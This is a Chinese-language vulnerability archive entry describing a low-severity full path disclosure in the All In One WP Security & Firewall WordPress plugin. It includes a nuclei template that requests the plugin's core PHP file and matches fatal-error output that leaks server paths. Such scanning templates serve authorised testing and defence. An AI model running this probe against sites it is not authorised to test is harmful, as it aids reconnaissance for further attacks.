---
title: 'wp-all-in-one-wp-security-and-firewall-fpd: All In One WP Security & Firewall - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: All In One WP Security & Firewall
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-all-in-one-wp-security-and-firewall-fpd.yaml
biupoc_url: https://poc.biu.life/ti/ScmKcdA3BWtjWuFkeXe_zeId9vLukBD2SOB0H7jriJ_ZzUshfn4TwnxyAoNR0etiHGVlJ20E_3DvXFG1YzN_iBM3Swg9pJu_hXI4L-X22Fye_Bhe1rjgdcxrWHl8kz4gHqAOFFSOpE1WKXUWH04
references:
- https://pentest-tools.com/vulnerabilities-exploits/all-in-one-wp-security-and-firewall-full-path-disclosure_28532
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-all-in-one-wp-security-and-firewall-fpd.yaml
- https://cve.imfht.com/poc_detail/92f4907f775f1ce993752ae0c1986a8d9c914beb
---

# wp-all-in-one-wp-security-and-firewall-fpd: All In One WP Security & Firewall - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ScmKcdA3BWtjWuFkeXe_zeId9vLukBD2SOB0H7jriJ_ZzUshfn4TwnxyAoNR0etiHGVlJ20E_3DvXFG1YzN_iBM3Swg9pJu_hXI4L-X22Fye_Bhe1rjgdcxrWHl8kz4gHqAOFFSOpE1WKXUWH04) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：All In One WP Security & Firewall
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

All In One WP Security & Firewall WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-all-in-one-wp-security-and-firewall-fpd

info:
  name: All In One WP Security & Firewall - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    All In One WP Security & Firewall WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/all-in-one-wp-security-and-firewall/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/all-in-one-wp-security-and-firewall/"
  tags: debug,wordpress,wp,wp-plugin,all-in-one-wp-security-and-firewall,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/all-in-one-wp-security-and-firewall/wp-security-core.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "all-in-one-wp-security-and-firewall")'
        condition: and
# digest: 4a0a00473045022100e4ec57ca43ef2b1706c630df6bbdaf726b2cb3e7091785a8833aff68a4b7e4cc022001e3880053e1cfa44284226066035c1bb936e8a7298386d012f418bc99765839:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-all-in-one-wp-security-and-firewall-fpd-all-in-one-wp-security-firewall-full-path-discl.yaml`](../../pocs/2026/2026_wp-all-in-one-wp-security-and-firewall-fpd-all-in-one-wp-security-firewall-full-path-discl.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-all-in-one-wp-security-and-firewall-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/all-in-one-wp-security-and-firewall-full-path-disclosure_28532
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-all-in-one-wp-security-and-firewall-fpd.yaml
- https://cve.imfht.com/poc_detail/92f4907f775f1ce993752ae0c1986a8d9c914beb
